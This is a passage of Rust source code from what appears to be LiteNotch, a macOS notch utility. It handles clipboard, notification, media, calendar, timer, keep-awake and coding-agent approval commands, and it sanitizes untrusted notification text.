            Command::ClipRemove { id } => {
                self.dirty |= self.clipboard.remove(id) && self.settings.general.persist_clipboard;
            }
            Command::ClipClear => {
                self.clipboard.clear(true);
                // Picked colours are saved whether or not history is.
                let had_colors = !self.colors.is_empty();
                self.colors.clear();
                self.dirty |= self.settings.general.persist_clipboard || had_colors;
            }
            Command::ClipQuery { query } => {
                if self.clip_query.is_empty() && !query.is_empty() {
                    self.count(Feature::ClipboardSearch, now);
                }
                self.clip_query = query;
            }
            Command::NotifyDismissBanner => {
                let events = self.notify.dismiss_banner(now);
                self.notify_events(events, now);
            }
            Command::NotifyDismiss { id } => {
                let events = self.notify.dismiss(id, now);
                self.notify_events(events, now);
            }
            Command::NotifyMarkRead => self.notify.mark_all_read(),
            Command::NotifyOpened { id } => {
                self.notify.mark_read(id);
            }
            Command::NotifyClear => self.notify.clear_history(),
            Command::Media { action } => {
                if self.media.active().is_some() {
                    fx.push(Effect::MediaCommand(action));
                    self.count(Feature::MediaControl, now);
                }
            }
            Command::LyricsShow { on } => self.lyrics.set_showing(on),
            Command::LyricsRetry => self.lyrics.retry(),
            Command::MediaSeek { secs } => {
                // Only inside a track of known length; NaN is in no range.
                let length = self.media.active().and_then(|n| n.duration_ms);
                if length.is_some_and(|d| (0.0..=d as f64 / 1000.0).contains(&secs)) {
                    fx.push(Effect::MediaSeek((secs * 1000.0) as u64));
                    self.count(Feature::MediaControl, now);
                }
            }
            Command::NotifySystem { app, title, body } => self.system_notify(app, title, body, now),
            Command::CalendarEvents { events } => self.calendar.set_events(events, now),
            Command::CalendarDetail { detail } => self.calendar.set_detail(*detail),
            Command::CalendarDetailClose => self.calendar.close_detail(),
            Command::CalendarRange {
                from_ms,
                to_ms,
                events,
            } => self.calendar.set_range(from_ms, to_ms, events, now),
            Command::CalendarRangeClose => self.calendar.close_range(now),
            Command::ClipCopyPlain { id } => {
                if let Some(item) = self.clipboard.get(id).filter(|i| i.kind != ClipKind::Image) {
                    fx.push(Effect::WriteClipboard(item.text.clone()));
                    self.count(Feature::ClipboardCopy, now);
                }
            }
            Command::TimerSet { secs } => self.dirty |= self.timer.set(secs),
            Command::TimerToggle => {
                if self.timer.toggle(now) {
                    self.count(Feature::TimerStart, now);
                }
            }
            Command::TimerReset => self.timer.reset(),
            Command::TimerAdd { secs } => {
                let before = self.timer.duration_secs();
                self.timer.add(secs, now);
                self.dirty |= self.timer.duration_secs() != before;
            }
            Command::MeetingLoad { preset } => {
                self.dirty |= self.meeting.load_preset(&preset);
            }
            Command::MeetingSet { title, items } => {
                self.dirty |= self.meeting.set_agenda(&title, &items);
            }
            Command::MeetingToggle => {
                let events = self.meeting.toggle(now);
                self.meeting_events(events, now);
            }
            Command::MeetingNext => {
                let events = self.meeting.next(now);
                self.meeting_events(events, now);
            }
            Command::MeetingReset => self.meeting.reset(),
            Command::ColorPicked { hex } => {
                if let Some(hex) = normalize_hex(&hex) {
                    fx.push(Effect::WriteClipboard(hex.clone()));
                    self.colors.retain(|c| *c != hex);
                    self.colors.insert(0, hex.clone());
                    self.colors.truncate(MAX_COLORS);
                    self.dirty = true;
                    self.count(Feature::ColorPick, now);
                    self.post(
                        NotificationInput {
                            source: "color".into(),
                            title: format!("Copied {hex}"),
                            body: "Colour picked from the screen.".into(),
                            priority: Priority::Normal,
                            group: Some("color".into()),
                            ttl_secs: Some(3),
                        },
                        now,
                    );
                }
            }
            Command::AgentDecide {
                request_id,
                decision,
            } => {
                // A request whose command is not fully visible cannot be
                // allowed from the notch, whatever the shell sends.
                let blocked = decision == Decision::Allow
                    && self
                        .agents
                        .pending()
                        .iter()
                        .any(|r| r.id == request_id && r.truncated);
                let decision = if blocked { Decision::Pass } else { decision };
                if let Some(resolved) = self.agents.decide(&request_id, decision, now) {
                    self.count(
                        match decision {
                            Decision::Allow => Feature::AgentAllow,
                            Decision::Deny => Feature::AgentDeny,
                            Decision::Pass => Feature::AgentPass,
                        },
                        now,
                    );
                    fx.push(Effect::Resolve(resolved));
                }
            }
            Command::AgentAnswer {
                request_id,
                answers,
            } => {
                if let Some(resolved) = self.agents.answer(&request_id, &answers, now) {
                    self.count(Feature::AgentAllow, now);
                    fx.push(Effect::Resolve(resolved));
                }
            }
            Command::UpdateCheck => {
                if self.update.start(false) {
                    fx.push(Effect::CheckUpdate);
                }
            }
            Command::FrontApp {
                bundle_id,
                tty,
                window,
            } => {
                // Only a plausible bundle id is kept; it never leaves memory.
                let before = self.front_app.take();
                self.front_app = bundle_id.filter(|b| {
                    !b.is_empty()
                        && b.len() <= 255
                        && b.chars()
                            .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
                });
                if self.front_app.is_some() && self.front_app != before {
                    self.dirty |= self.wellness.app_switch(now, self.utc_offset_secs);
                }
                self.front_tty = tty.filter(|t| crate::agent::valid_tty(t));
                // A title is anyone's text: anything a session's folder name
                // could not be (control or bidi characters, too long) is dropped.
                self.front_window = window.filter(|w| {
                    w.chars().count() <= 60
                        && !w.chars().any(char::is_control)
                        && crate::agent::sanitize(w) == *w
                });
            }
            Command::ClaudeOauthUsage { body, error } => {
                if self.settings.agent.oauth_usage {
                    let entry = self.oauth_usage.get_or_insert_with(WebReading::default);
                    match body.as_deref().and_then(crate::usage::parse_claude_web) {
                        Some((five, seven)) => {
                            *entry = WebReading {
                                five_hour: five,
                                seven_day: seven,
                                updated_ms: now,
                                error: None,
                            };
                        }
                        None => {
                            let why = error.unwrap_or_else(|| "Unexpected answer".into());
                            entry.error = Some(truncate_chars(&sanitize(&why), 80));
                        }
                    }
                }
            }
            Command::AntigravityPermissions { preset } => {
                let ok = preset.len() <= 64
                    && preset.chars().all(|c| c.is_ascii_uppercase() || c == '_');
                self.antigravity_preset = ok.then_some(preset);
            }
            Command::AntigravityQuota { body } => {
                if self.settings.agent.antigravity_usage {
                    if let Some(groups) = crate::usage::parse_antigravity_quota(&body) {
                        self.usage.set_antigravity_limits(groups, now);
                    }
                }
            }
            Command::ClaudeWebUsage {
                account,
                body,
                error,
            } => {
                let known = self
                    .settings
                    .agent
                    .web_accounts
                    .iter()
                    .any(|a| a.id == account);
                if known {
                    let entry = self.web_usage.entry(account).or_default();
                    match body.as_deref().and_then(crate::usage::parse_claude_web) {
                        Some((five, seven)) => {
                            *entry = WebReading {
                                five_hour: five,
                                seven_day: seven,
                                updated_ms: now,
                                error: None,
                            };
                        }
                        None => {
                            let why = error.unwrap_or_else(|| "Unexpected answer".into());
                            entry.error = Some(truncate_chars(&sanitize(&why), 80));
                        }
                    }
                }
            }
            Command::AgentActivity { session_id } => {
                self.activity_open = session_id.clone();
                let ids: Vec<String> = match session_id {
                    Some(id) => vec![id],
                    None => self
                        .agents
                        .sessions()
                        .iter()
                        .map(|s| s.id.clone())
                        .collect(),
                };
                for session_id in ids {
                    if self.agents.sessions().iter().any(|s| s.id == session_id)
                        && crate::agent::activity::valid_session_id(&session_id)
                    {
                        let history = self.activity_open.as_ref() == Some(&session_id);
                        fx.push(Effect::ReadActivity {
                            session_id,
                            history,
                        });
                    }
                }
            }
            Command::AgentActivityClose => {
                self.activity_open = None;
                for a in self.activity.values_mut() {
                    a.history.clear();
                    a.history_cut = false;
                }
            }
            Command::AgentSeen { session_id } => {
                if self.agents.sessions().iter().any(|s| s.id == session_id) {
                    self.notify
                        .mark_group_read("agent", &format!("agent-{session_id}"));
                    self.attended.insert(session_id);
                }
            }
            Command::CaffeineToggle => {
                let on = self.caffeine.snapshot(now).mode != AwakeMode::Off;
                let effects = if on {
                    self.caffeine.deactivate(now)
                } else {
                    self.count(Feature::CaffeineOn, now);
                    self.caffeine
                        .activate(self.settings.caffeine.default_mode, None, now)
                };
                self.caffeine_effects(effects, now, fx);
            }
            Command::CaffeineActivate {
                mode,
                duration_secs,
            } => {
                if mode != AwakeMode::Off {
                    self.count(Feature::CaffeineOn, now);
                }
                let effects = self.caffeine.activate(mode, duration_secs, now);
                self.caffeine_effects(effects, now, fx);
            }
            Command::CaffeineLid { on } => {
                if on {
                    self.count(Feature::LidModeOn, now);
                }
                // A saved choice, not an action: it applies now if keep awake
                // is on, and every time it is turned on after.
                let mut settings = self.settings.clone();
                settings.caffeine.lid_closed = on;
                self.set_settings(settings, now, fx);
            }
            Command::SetSettings { settings } => self.set_settings(*settings, now, fx),
            Command::ScreenAway { away } => self.away = away,
            Command::PowerStatus { percent, plugged } => {
                self.power_status(percent.min(100), plugged, now)
            }
            Command::AudioOutput { name } => self.audio_output(&name, now),
            Command::Thermal { level } => self.thermal(level, now),
            Command::Level { kind, pct, muted } => self.level(kind, pct, muted, now),
            Command::MicInUse { on } => self.mic_in_use = on,
            Command::CameraInUse { on } => self.camera_in_use = on,
            Command::BodyDrink => {
                if self.body.drink(!self.is_away(), now).is_some() {
                    self.dirty = true;
                    self.wellness.drink(now, self.utc_offset_secs);
                }
            }
            Command::BodyStretch => {
                if self.body.stretch(!self.is_away(), now).is_some() {
                    self.dirty = true;
                    self.wellness.stretch(now, self.utc_offset_secs);
                }
            }
            Command::PanelOpened => self.count(Feature::PanelOpen, now),
            Command::TabOpened { tab } => self.count(
                match tab {
                    Tab::Home => Feature::TabHome,
                    Tab::Music => Feature::TabMusic,
                    Tab::Timer => Feature::TabTimer,
                    Tab::Clipboard => Feature::TabClipboard,
                    Tab::Agents => Feature::TabAgents,
                    Tab::Inbox => Feature::TabInbox,
                    Tab::Settings => Feature::TabSettings,
                    Tab::Calendar => Feature::TabCalendar,
                    Tab::Notes => Feature::TabNotes,
                    Tab::Mac => Feature::TabMac,
                    Tab::Wellness => Feature::TabWellness,
                    Tab::Shelf => Feature::TabShelf,
                },
                now,
            ),
            Command::WellnessClear => {
                self.wellness.clear(now);
                self.dirty = true;
            }
            Command::AnalyticsClear => {
                self.analytics.clear();
                self.dirty = true;
            }
            Command::SetUtcOffset { secs } => self.set_utc_offset(secs),
            Command::Refresh => {}
        }
    }

    fn set_utc_offset(&mut self, secs: i32) {
        // Real offsets are within a day; anything else is a bad caller.
        let secs = secs.clamp(-86_400, 86_400);
        self.utc_offset_secs = secs;
        self.settings.pomodoro.utc_offset_secs = secs;
        self.pomodoro.set_config(self.settings.pomodoro.clone());
    }

    fn set_settings(&mut self, mut settings: Settings, now: u64, fx: &mut Vec<Effect>) {
        settings.appearance.accent = normalize_accent(&settings.appearance.accent);
        // The offset comes from the system, not from the settings form.
        settings.pomodoro.utc_offset_secs = self.utc_offset_secs;
        self.pomodoro.set_config(settings.pomodoro.clone());
        self.clipboard.set_config(settings.clipboard.clone());
        self.notify.set_config(settings.notify.clone());
        let lid_effects = self.caffeine.set_config(settings.caffeine.clone());
        self.caffeine_effects(lid_effects, now, fx);
        self.agents.set_config(settings.agent.clone());
        self.calendar.set_config(settings.calendar.clone());
        settings.notch = settings.notch.normalized();
        // The clipboard's keys cannot be shared: one hot key would not register.
        let clip = &self.clipboard.config().shortcut_key;
        let fallback = if clip == DEFAULT_PANEL_SHORTCUT {
            FALLBACK_PANEL_SHORTCUT
        } else {
            DEFAULT_PANEL_SHORTCUT
        };
        settings.general.panel_shortcut_key =
            crate::clipboard::normalize_shortcut(&settings.general.panel_shortcut_key)
                .filter(|k| k != clip)
                .unwrap_or_else(|| fallback.to_owned());
        settings.sound = settings.sound.normalized();
        settings.day = settings.day.normalized();
        settings.body = settings.body.normalized();
        settings.mac = settings.mac.normalized();
        settings.eq = settings.eq.normalized();
        settings.mixer = settings.mixer.normalized();
        settings.keyboard = settings.keyboard.normalized();
        settings.tab_bar = settings.tab_bar.normalized();
        settings.home = settings.home.normalized(settings.day.home_card);
        self.body.set_config(&settings.body, !self.is_away(), now);
        (self.wellness).set_config(settings.wellness.clone(), now, self.utc_offset_secs);
        if !settings.media.enabled {
            self.media.set(None);
        }
        self.analytics.set_config(settings.analytics.clone());
        // Store what the modules accepted after clamping.
        settings.pomodoro = self.pomodoro.config().clone();
        settings.clipboard = self.clipboard.config().clone();
        settings.notify = self.notify.config().clone();
        settings.caffeine = self.caffeine.config().clone();
        settings.agent = self.agents.config().clone();
        if !settings.agent.oauth_usage {
            self.oauth_usage = None;
        }
        let accounts = &settings.agent.web_accounts;
        self.web_usage
            .retain(|id, _| accounts.iter().any(|a| &a.id == id));
        settings.calendar = self.calendar.config().clone();
        settings.peek = settings.peek.sanitized();
        self.settings = settings;
        self.dirty = true;
        self.count(Feature::SettingsChange, now);
    }

    /// Runs every timer and derived rule until nothing more changes at `now`.
    fn settle(&mut self, now: u64, fx: &mut Vec<Effect>) {
        self.settled_ms = now;
        self.day_wake = day::next_deadline(&self.settings.day, now, self.utc_offset_secs);
        // The gauges list only resets still to come, so this is never past.
        self.usage_wake = self
            .usage_gauge(now)
            .and_then(|g| g.gauges.iter().filter_map(|w| w.resets_at_ms).min());
        let events = self.pomodoro.tick(now);
        self.pomodoro_events(events, now);
        let effects = self.caffeine.tick(now);
        self.caffeine_effects(effects, now, fx);
        for resolved in self.agents.tick(now) {
            self.count(Feature::AgentPass, now);
            fx.push(Effect::Resolve(resolved));
        }
        let events = self.meeting.tick(now);
        self.meeting_events(events, now);
        if self.timer.tick(now) {
            self.ended = true;
            self.post(
                NotificationInput {
                    source: "timer".into(),
                    title: "Timer done".into(),
                    body: format!("{} is up.", duration_label(self.timer.duration_secs())),
                    priority: Priority::High,
                    group: Some("timer".into()),
                    ttl_secs: None,
                },
                now,
            );
        }
        for alert in self.calendar.tick(now) {
            self.calendar_alert(alert, now);
        }
        // A notice goes with its event: ended, moved or deleted. Ends are
        // calendar deadlines already, so this needs no wake-up of its own.
        let calendar = &self.calendar;
        let events = self.notify.remove_where(
            |n| n.source == "calendar" && !n.group.as_deref().is_some_and(|g| calendar.keeps(g)),
            now,
        );
        self.notify_events(events, now);
        let offset = self.settings.pomodoro.utc_offset_secs;
        self.usage.set_day(local_day_start_ms(now, offset));
        self.sync_dnd(now);
        let events = self.notify.tick(now);
        self.notify_events(events, now);
        self.settle_peeks(now);
        let wander_pct = self.body.wander_pct(now);
        self.dirty |= self
            .wellness
            .settle(now, self.utc_offset_secs, !self.is_away(), wander_pct);
        if self
            .update
            .auto_due(self.settings.general.check_updates, now)
            && self.update.start(true)
        {
            fx.push(Effect::CheckUpdate);
        }
    }

    /// The answer to a check. A newer version the daily check finds for the
    /// first time is announced once.
    fn update_checked(&mut self, answer: Result<Release, String>, now: u64) {
        let on = self.settings.general.check_updates;
        if let Some(release) = self.update.finish(answer, on, now) {
            self.post(
                NotificationInput {
                    source: "update".into(),
                    title: format!("LiteNotch {} is available", release.version),
                    body: "Settings › Privacy & updates has how to update.".into(),
                    priority: Priority::Normal,
                    group: Some("update".into()),
                    ttl_secs: None,
                },
                now,
            );
        }
    }

    /// A reminder or a start. High priority: a meeting is worth breaking
    /// into a focus session for. The start replaces the reminder.
    fn calendar_alert(&mut self, alert: CalendarAlert, now: u64) {
        let (event, when) = match alert {
            CalendarAlert::Soon { event, minutes } => (event, format!("Starts in {minutes} min")),
            CalendarAlert::Started { event } => (event, CALENDAR_STARTING.to_string()),
        };
        let body = if event.location.is_empty() {
            when
        } else {
            format!("{when} \u{b7} {}", event.location)
        };
        self.count(Feature::CalendarAlert, now);
        let group = Some(crate::calendar::notice_group(&event));
        self.post(
            NotificationInput {
                source: "calendar".into(),
                title: event.title,
                body,
                priority: Priority::High,
                group,
                ttl_secs: None,
            },
            now,
        );
    }

    fn sync_dnd(&mut self, now: u64) {
        let want = self.settings.notify.dnd_during_focus && self.pomodoro.is_focus_running();
        if want != self.dnd {
            self.dnd = want;
            let events = self.notify.set_dnd(want, now);
            self.notify_events(events, now);
        }
    }

    fn pomodoro_events(&mut self, events: Vec<PomodoroEvent>, now: u64) {
        if events.is_empty() {
            return;
        }
        // Lift focus silence first so the "focus done" notice is shown.
        self.sync_dnd(now);
        for event in events {
            let PomodoroEvent::PhaseCompleted {
                phase,
                skipped: false,
            } = event
            else {
                continue;
            };
            let (title, body) = match phase {
                Phase::Focus => {
                    self.count(Feature::PomodoroComplete, now);
                    self.dirty = true;
                    self.ended = true;
                    ("Focus complete", "Time for a break.")
                }
                Phase::ShortBreak | Phase::LongBreak => {
                    self.break_done(now);
                    self.dirty |= self.wellness.break_done(now, self.utc_offset_secs);
                    self.ended = true;
                    ("Break over", "Ready for the next focus?")
                }
                Phase::Idle => continue,
            };
            self.post(
                NotificationInput {
                    source: "pomodoro".into(),
                    title: title.into(),
                    body: body.into(),
                    priority: Priority::High,
                    group: Some("pomodoro".into()),
                    ttl_secs: None,
                },
                now,
            );
        }
    }

    fn caffeine_effects(&mut self, effects: Vec<CaffeineEffect>, now: u64, fx: &mut Vec<Effect>) {
        for effect in effects {
            match effect {
                CaffeineEffect::SetAssertion(mode) => {
                    self.wanted_assertion = mode;
                    fx.push(Effect::SetAssertion(self.effective_assertion()));
                }
                CaffeineEffect::EnableLid => fx.push(Effect::EnableLid),
                CaffeineEffect::DisableLid => fx.push(Effect::DisableLid),
                CaffeineEffect::Notice { title, body } => self.post(
                    NotificationInput {
                        source: "caffeine".into(),
                        title,
                        body,
                        priority: Priority::High,
                        group: Some("caffeine".into()),
                        ttl_secs: None,
                    },
                    now,
                ),
            }
        }
    }

    /// With the lid shut in closed-lid mode nobody can see the display, so
    /// only the system is kept awake.
    fn effective_assertion(&self) -> AwakeMode {
        if self.lid_shut && self.wanted_assertion == AwakeMode::Display {
            AwakeMode::System
        } else {
            self.wanted_assertion
        }
    }

    fn clamshell(&mut self, closed: bool, external_display: bool, fx: &mut Vec<Effect>) {
        let lid_on = self.caffeine.snapshot(0).lid == LidState::On;
        let shut = closed && !external_display && lid_on;
        if shut == self.lid_shut {
            return;
        }
        let before = self.effective_assertion();
        self.lid_shut = shut;
        let after = self.effective_assertion();
        if before != after {
            fx.push(Effect::SetAssertion(after));
        }
        if shut {
            fx.push(Effect::SleepDisplay);
        }
    }

    /// Closed-lid mode is on (or being turned on): the runtime should report
    /// the lid's state.
    pub fn wants_clamshell_updates(&self) -> bool {
        self.caffeine.snapshot(0).lid != LidState::Off || self.lid_shut
    }

    fn meeting_events(&mut self, events: Vec<MeetingEvent>, now: u64) {
        for event in events {
            let (title, body) = match event {
                MeetingEvent::Started => {
                    self.count(Feature::MeetingStart, now);
                    continue;
                }
                MeetingEvent::TimeUp { item, next } => (
                    format!("Time's up: {item}"),
                    match next {
                        Some(next) => format!("Next: {next}"),
                        None => "Last item. Wrap up when ready.".to_string(),
                    },
                ),
                MeetingEvent::Finished {
                    planned_secs,
                    elapsed_secs,
                } => {
                    self.count(Feature::MeetingFinish, now);
                    (
                        "Meeting finished".to_string(),
                        format!(
                            "Took {} min, planned {} min.",
                            elapsed_secs.div_ceil(60),
                            planned_secs / 60
                        ),
                    )
                }
            };
            self.post(
                NotificationInput {
                    source: "meeting".into(),
                    title,
                    body,
                    priority: Priority::High,
                    group: Some("meeting".into()),
                    ttl_secs: None,
                },
                now,
            );
        }
    }

    fn post(&mut self, input: NotificationInput, now: u64) {
        let (_, events) = self.notify.post(input, now);
        self.notify_events(events, now);
    }

    fn notify_events(&mut self, events: Vec<NotifyEvent>, now: u64) {
        for event in events {
            match event {
                NotifyEvent::BannerShown { .. } => self.count(Feature::NotificationShown, now),
                NotifyEvent::HeldDelivered { count } => {
                    let noun = if count == 1 {
                        "notification"
                    } else {
                        "notifications"
                    };
                    self.post(
                        NotificationInput {
                            source: "litenotch".into(),
                            title: "While you were focusing".into(),
                            body: format!("{count} {noun} waiting in the inbox."),
                            priority: Priority::Normal,
                            group: Some("held".into()),
                            ttl_secs: None,
                        },
                        now,
                    );
                }
                NotifyEvent::BannerHidden { .. } => {}
            }
        }
    }

    /// Notifications from other local processes are untrusted: text is
    /// sanitized and capped, and they can neither claim `Critical` nor pin a
    /// banner.
    fn external_notify(&mut self, mut input: NotificationInput, now: u64) {
        // Only the core marks a notification as another app's banner.
        if input
            .group
            .as_deref()
            .is_some_and(|g| g.starts_with(SYSTEM_GROUP))
        {
            input.group = None;
        }
        // Nor may a script pose as LiteNotch or an agent: those sources pick
        // where a click goes and replace the real notification of their group.
        if RESERVED_SOURCES.contains(&input.source.trim()) {
            input.source = format!("{} (script)", input.source.trim());
        }
        self.post_capped(input, now);
    }

    /// Sanitizes and caps a notification whose text came from outside.
    fn post_capped(&mut self, mut input: NotificationInput, now: u64) {
        input.source = truncate_chars(&sanitize(&input.source), EXTERNAL_SOURCE_CHARS);
        if input.source.is_empty() {
            input.source = "external".into();
        }
        input.title = truncate_chars(&sanitize(&input.title), EXTERNAL_TITLE_CHARS);
        input.body = truncate_chars(&sanitize(&input.body), EXTERNAL_BODY_CHARS);
        input.priority = input.priority.min(Priority::High);
        input.ttl_secs = input.ttl_secs.map(|t| t.clamp(1, EXTERNAL_MAX_TTL_SECS));
        if input.title.is_empty() && input.body.is_empty() {
            return;
        }
        self.count(Feature::ExternalNotify, now);
        self.post(input, now);
    }

    /// Where clicking a notification goes: the app it came from, the
    /// session's terminal, or the tab that belongs to it.
    fn open_target(&self, n: &Notification) -> Option<OpenTarget> {
        let tab = |tab: &str, pane: Option<&str>| {
            Some(OpenTarget::Tab {
                tab: tab.into(),
                pane: pane.map(str::to_owned),
            })
        };
        if n.group
            .as_deref()
            .is_some_and(|g| g.starts_with(SYSTEM_GROUP))
        {
            return Some(OpenTarget::AppNamed {
                name: n.source.clone(),
            });
        }
        match n.source.as_str() {
            "agent" => {
                let session = n.group.as_deref()?.strip_prefix("agent-")?;
                let found = self.agents.sessions().iter().find(|s| s.id == session);
                match found.and_then(|s| s.app.clone()) {
                    Some(bundle_id) => Some(OpenTarget::App {
                        bundle_id,
                        tty: found.and_then(|s| s.tty.clone()),
                    }),
                    None => tab("agents", Some("sessions")),
                }
            }
            "pomodoro" => tab("timer", Some("focus")),
            "meeting" => tab("timer", Some("meeting")),
            "timer" => tab("timer", Some("countdown")),
            "usage" => tab("agents", Some("usage")),
            // The focus summary points at the held items, which are in the inbox.
            "litenotch" if n.group.as_deref() == Some("held") => tab("inbox", None),
            "litenotch" => tab("agents", Some("sessions")),
            "caffeine" => tab("settings", Some("keep_awake")),
            "color" => tab("clipboard", None),
            // The event's own page: the pane is `<start>-<id>`, as in the group.
            "calendar" => tab(
                "calendar",
                n.group.as_deref().and_then(|g| g.strip_prefix("calendar-")),
            ),
            "update" => tab("settings", Some("general")),
            _ => None,
        }
    }

    /// A banner from another app. The text is whatever that app put on
    /// screen, so it gets the same treatment as a socket notification.
    fn system_notify(&mut self, app: String, title: String, body: String, now: u64) {
        if !self.settings.notify.system {
            return;
        }
        self.system_seq = self.system_seq.wrapping_add(1);
        self.post_capped(
            NotificationInput {
                source: app,
                title,
                body,
                priority: Priority::Normal,
                group: Some(format!("{SYSTEM_GROUP}{}", self.system_seq)),
                ttl_secs: None,
            },
            now,
        );
    }

    fn usage_alerts(&mut self, now: u64) {
        if !self.settings.general.usage_alerts {
            return;
        }
        let snap = self.usage.snapshot(now);
        let windows = [("5-hour", &snap.five_hour), ("7-day", &snap.seven_day)];
        for (i, (label, window)) in windows.into_iter().enumerate() {
            let Some(window) = window else { continue };
            let level = USAGE_ALERT_LEVELS
                .iter()
                .rev()
                .copied()
                .find(|l| window.used_pct >= f32::from(*l))
                .unwrap_or(0);
            if level > self.usage_alerted[i] {
                self.post(
                    NotificationInput {
                        source: "usage".into(),
                        title: format!("{label} limit at {:.0}%", window.used_pct),
                        body: "Claude usage is getting close to the limit.".into(),
                        // The first level can wait for the end of a focus
                        // session; the last one means work is about to stop.
                        priority: if level >= USAGE_ALERT_LEVELS[USAGE_ALERT_LEVELS.len() - 1] {
                            Priority::High
                        } else {
                            Priority::Normal
                        },
                        group: Some(format!("usage-{i}")),
                        ttl_secs: None,
                    },
                    now,
                );
            }
            // Dropping back below a level (the window reset) re-arms it.
            self.usage_alerted[i] = level;
        }
    }

    pub fn view(&self, now: u64) -> ViewModel {
        let pomo = self.pomodoro.snapshot(now);
        let running = pomo.run_state == RunState::Running;
        let pomodoro = PomodoroView {
            phase: pomo.phase,
            run_state: pomo.run_state,
            remaining_secs: if running {
                pomo.total_secs
            } else {
                pomo.remaining_secs
            },
            total_secs: pomo.total_secs,
            ends_at_ms: self.pomodoro.next_deadline(),
            round: pomo.round,
            rounds_before_long: pomo.rounds_before_long,
            completed_today: pomo.completed_today,
            focus_secs_today: pomo.focus_secs_today,
        };
        let media = self.media.active().map(|np| MediaView {
            app: np.app.clone(),
            title: np.title.clone(),
            artist: np.artist.clone(),
            album: np.album.clone(),
            playing: np.playing,
            duration_ms: np.duration_ms,
            position_ms: np.position_ms,
            position_at_ms: np.updated_ms,
            controllable: true,
            artwork_path: np.artwork_path.clone(),
            changed_at_ms: self.track_at,
        });
        let matches = self.clipboard.search(&self.clip_query);
        let clipboard = ClipboardView {
            total: matches.len(),
            items: matches
                .into_iter()
                .take(CLIP_VIEW_ITEMS)
                .map(|item| ClipView {
                    id: item.id,
                    kind: item.kind,
                    preview: ClipboardHistory::preview(&item.text, CLIP_PREVIEW_CHARS),
                    source_app: item.source_app.clone(),
                    created_ms: item.created_ms,
                    pinned: item.pinned,
                    image_path: item.image_path.clone(),
                    rich: item.rich_path.is_some(),
                    files: match item.kind {
                        ClipKind::Files => item
                            .text
                            .lines()
                            .filter(|l| l.starts_with('/'))
                            .take(CLIP_VIEW_FILES)
                            .map(str::to_owned)
                            .collect(),
                        _ => Vec::new(),
                    },
                })
                .collect(),
            query: self.clip_query.clone(),
        };
        let with_target = |n: &Notification| Notification {
            open: self.open_target(n),
            ..n.clone()
        };
        let inbox = InboxView {
            banner: self.notify.current_banner().map(|n| Notification {
                action: self.banner_action(n),
                ..with_target(n)
            }),
            history: self
                .notify
                .history()
                .iter()
                .take(HISTORY_VIEW_ITEMS)
                .map(with_target)
                .collect(),
            unread: self.notify.unread_count(),
            dnd: self.dnd,
        };
        let agents = AgentsView {
            sessions: self.agents.sessions().to_vec(),
            activity: self.activity.clone(),
            pending: self.agents.pending().to_vec(),
            hooks_installed: self.hooks_installed,
            other_copies: self.other_copies.0,
            other_copies_missing: self.other_copies.1,
            statusline_installed: self.statusline_installed,
            connectors: self.connectors.clone(),
        };
        let caf = self.caffeine.snapshot(now);
        let caffeine = CaffeineView {
            mode: caf.mode,
            lid: caf.lid,
            until_ms: caf.until_ms,
            guard: caf.guard,
        };
        let today = day_index(now, self.utc_offset_secs);
        let (compact, compact_secondary, compact_elsewhere) =
            self.compact(&pomodoro, &media, &inbox, &agents, &caffeine, now);
        let shows_dot = self.settings.notch.waiting_dot && self.settings.agent.enabled;
        let sessions_waiting = agents
            .sessions
            .iter()
            .filter(|s| match s.status {
                AgentStatus::WaitingInput => !self.attended.contains(&s.id),
                status => status == AgentStatus::WaitingApproval,
            })
            .count() as u32;
        // The dot is for input and notices: an approval has the notch itself.
        let input_waiting = agents
            .sessions
            .iter()
            .any(|s| s.status == AgentStatus::WaitingInput && !self.attended.contains(&s.id));
        let waiting = shows_dot
            && (input_waiting
                || self
                    .notify
                    .history()
                    .iter()
                    .any(|n| n.source == "agent" && !n.read));
        let waiting_count = if waiting && self.settings.notch.waiting_count && sessions_waiting > 1
        {
            sessions_waiting
        } else {
            0
        };
        ViewModel {
            attention: matches!(compact.kind, ActivityKind::Approval | ActivityKind::Banner),
            compact,
            compact_secondary,
            compact_elsewhere,
            waiting,
            waiting_count,
            pomodoro,
            media,
            clipboard,
            inbox,
            agents,
            usage: {
                // Status lines arrive every few seconds; minute granularity
                // keeps an unchanged reading from re-sending the view model.
                let mut usage = self.usage.snapshot(now);
                usage.updated_ms -= usage.updated_ms % 60_000;
                // The model name comes from outside like any other text shown.
                usage.model = usage.model.map(|m| truncate_chars(&sanitize(&m), 60));
                usage.web = self
                    .settings
                    .agent
                    .web_accounts
                    .iter()
                    .map(|a| {
                        let r = self.web_usage.get(&a.id).cloned().unwrap_or_default();
                        WebUsage {
                            id: a.id.clone(),
                            label: a.label.clone(),
                            five_hour: r.five_hour,
                            seven_day: r.seven_day,
                            updated_ms: r.updated_ms - r.updated_ms % 60_000,
                            error: r.error,
                        }
                    })
                    .collect();
                // The Usage tab and the status line text show the same
                // terminal numbers as the gauges.
                let (five, seven) = self.terminal_windows(&usage, now);
                usage.five_hour = five;
                usage.seven_day = seven;
                usage.oauth = self.oauth_usage.as_ref().map(|r| WebUsage {
                    id: "claude-code".into(),
                    label: "Claude Code login".into(),
                    five_hour: r.five_hour.clone(),
                    seven_day: r.seven_day.clone(),
                    updated_ms: r.updated_ms - r.updated_ms % 60_000,
                    error: r.error.clone(),
                });
                usage
            },
            caffeine,
            meeting: self.meeting.view(),
            timer: self.timer.view(),
            calendar: self.calendar.view(now),
            day: day::today(&self.settings.day, now, self.utc_offset_secs),
            body: self.body.view(),
            wellness: self.wellness.view(now, self.utc_offset_secs),
            wellness_kept: self.wellness.days_kept(),
            colors: self.colors.clone(),
            analytics: self
                .analytics
                .totals(today.saturating_sub(ANALYTICS_VIEW_DAYS - 1)),
            update: self.update.view(),
            lyrics: self.lyrics.view(
                self.media.active().and_then(crate::lyrics::Track::of),
                self.settings.media.lyrics,
            ),
            settings: self.settings.clone(),
        }
    }

    /// The button a banner offers, if any: the notice that an event is
    /// starting offers to pause a focus session that is running.
    /// The reminder that the user is still working during a break offers to
    /// skip it. The finished countdown offers to run again while it still
    /// shows as done.
    fn banner_action(&self, n: &Notification) -> Option<BannerAction> {
        if n.source == "timer" {
            return (self.timer.run_state() == TimerRun::Done).then_some(BannerAction::TimerAgain);
        }
        if n.source == "pomodoro" && n.title == presentation::STILL_WORKING_BANNER {
            return self.break_running(0).then_some(BannerAction::SkipBreak);
        }
        if n.source == "litenotch" && n.title == SLEEP_LEFT_DISABLED {
            return Some(BannerAction::RestoreSleep);
        }
